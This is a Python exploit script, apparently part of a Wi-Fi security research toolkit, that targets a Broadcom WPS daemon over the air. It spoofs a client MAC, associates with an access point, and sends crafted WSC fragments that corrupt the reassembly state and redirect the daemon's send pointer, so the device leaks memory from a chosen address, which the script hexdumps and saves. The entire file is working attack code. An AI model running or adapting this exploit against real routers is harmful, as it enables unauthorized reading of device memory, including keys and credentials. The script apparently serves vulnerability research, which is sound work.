#!/usr/bin/env python3
"""Arbitrary read: point next_frag_to_send at an absolute address and FACK.

Needs the daemon's reassembly state at zero (probe_reset + probe_state) and a
known absolute target. Tail offsets are the source layout, confirmed live:

    frags_received +0x800 total_bytes_to_recv   +0x804 total_received
    +0x808 next_frag_to_send                    +0x80C frag_size
    +0x81C last_sent                            +0x838 send_data
    +0x83C eap_frag_threshold

sendNextFrag() advances the pointer by eap_frag_threshold (1398) and rebuilds
a 32-byte EAPOL/WPS header at (target - 32), then sends `length` bytes from
`target`. The 32 bytes below the target must be writable.

Stages:
  1  drive total_received to 0x808 with a two-fragment copy
  2  one 8-byte copy at 0x808: next_frag = target - 1398, frag_size = 1398 + len
  3  WPS_FRAG_ACK -> the daemon sends `len` bytes from `target`
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_captures import sink  # noqa: E402
from wifit3_wpsplinter import _u32, _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

FRAG_MAX = 1398
TR_SET = 0x808          # where stage 2 writes next_frag + frag_size


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth/disassoc reason {ev.leave_reason}"
    if ev.eap is not None:
        return (f"eap id={ev.eap.eap_id} code={ev.eap.eap_code} "
                f"op=0x{ev.eap.wsc_opcode:02x} attrs={len(ev.eap.raw_wsc_attrs)}")
    return "event"


async def await_fack(transport, expected_id: int, wait: float):
    deadline = time.monotonic() + wait
    while (remaining := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev
        if ev.eap is not None and ev.eap.eap_code == M.EAP_REQUEST \
                and ev.eap.wsc_opcode == M.WSC_FRAG_ACK and not ev.eap.raw_wsc_attrs \
                and ev.eap.eap_id == (expected_id & 0xFF):
            return ev
    return None


async def await_leak(transport, wait: float, min_id: int, length: int):
    deadline = time.monotonic() + wait
    while (remaining := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev
        if ev.eap is not None and ev.eap.eap_code == M.EAP_REQUEST \
                and len(ev.eap.raw_wsc_attrs) == length and ev.eap.eap_id == ((min_id + 1) & 0xFF):
            return ev
    return None


def hexdump(data: bytes) -> None:
    for i in range(0, len(data), 16):
        c = data[i:i + 16]
        print(f"  {i:04x}  " + " ".join(f"{x:02x}" for x in c).ljust(47)
              + "  " + "".join(chr(x) if 32 <= x < 127 else "." for x in c))


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    try:
        if not await assoc.associate(attempts=2):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1
        _identity_id, wsc_id, early = await enter_wps(transport, send)
        if early is not None:
            print(f"[-] WPS ended early: {describe(early)}")
            return 1
        if wsc_id is None:
            print("[-] no WSC_START")
            return 1
        eap_id = wsc_id
        print(f"[*] WPS entered, id {eap_id}; target 0x{args.target:x} len {args.length}")

        total_len = TR_SET - 14
        first = min(FRAG_MAX, total_len)
        rest = total_len - first
        value = TR_SET - rest
        payload = bytearray(b"\x41" * total_len)
        payload[0x804 - 14:0x804 - 10] = _u32(value)
        # Shift the first id: an id equal to the daemon's eap_id-1 is dropped as
        # a retransmission when enter_wps only caught the identity request (id 0).
        fid = 0x55
        await send(_wsc(fid, bytes(payload[:first]), declared=0xFFFF, mf=True))
        ev = await await_fack(transport, (eap_id + 1) & 0xFF, args.wait)
        print(f"[*] stage1 frag1: {describe(ev)}")
        if ev is None or ev.eap is None:
            return 1
        await send(_wsc(ev.eap.eap_id, bytes(payload[first:]), mf=True))
        ev = await await_fack(transport, ev.eap.eap_id + 1, args.wait)
        print(f"[*] stage1 frag2: {describe(ev)}")
        if ev is None or ev.eap is None:
            return 1

        ptr = args.target - FRAG_MAX
        stage2 = _u32(ptr) + _u32(FRAG_MAX + args.length)
        await send(_wsc(ev.eap.eap_id, stage2, mf=True))
        ev = await await_fack(transport, ev.eap.eap_id + 1, args.wait)
        print(f"[*] stage2 write: {describe(ev)}")
        if ev is None or ev.eap is None:
            return 1

        transport.drain()
        await send(_wsc(ev.eap.eap_id, b"", opcode=M.WSC_FRAG_ACK))
        lev = await await_leak(transport, args.wait, ev.eap.eap_id, args.length)
        print(f"[*] read: {describe(lev)}")
        if lev is None or lev.eap is None:
            return 1
        data = bytes(lev.eap.raw_wsc_attrs)
        print(f"[=] {len(data)} bytes from 0x{args.target:x}")
        hexdump(data[: args.hexdump])
        out = sink(f"read_{args.target:08x}_{int(time.time())}.bin")
        out.write_bytes(data)
        print(f"[=] saved {out}")
        return 0
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--mac", default="")
    parser.add_argument("--target", type=lambda s: int(s, 0), required=True)
    parser.add_argument("--length", type=int, default=256)
    parser.add_argument("--hexdump", type=int, default=256)
    parser.add_argument("--wait", type=float, default=5.0)
    args = parser.parse_args()
    if not 1 <= args.length < FRAG_MAX:
        parser.error("--length must be between 1 and 1397")
    if args.target < FRAG_MAX or args.target + args.length > 0x100000000:
        parser.error("target range exceeds the 32-bit address space")
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
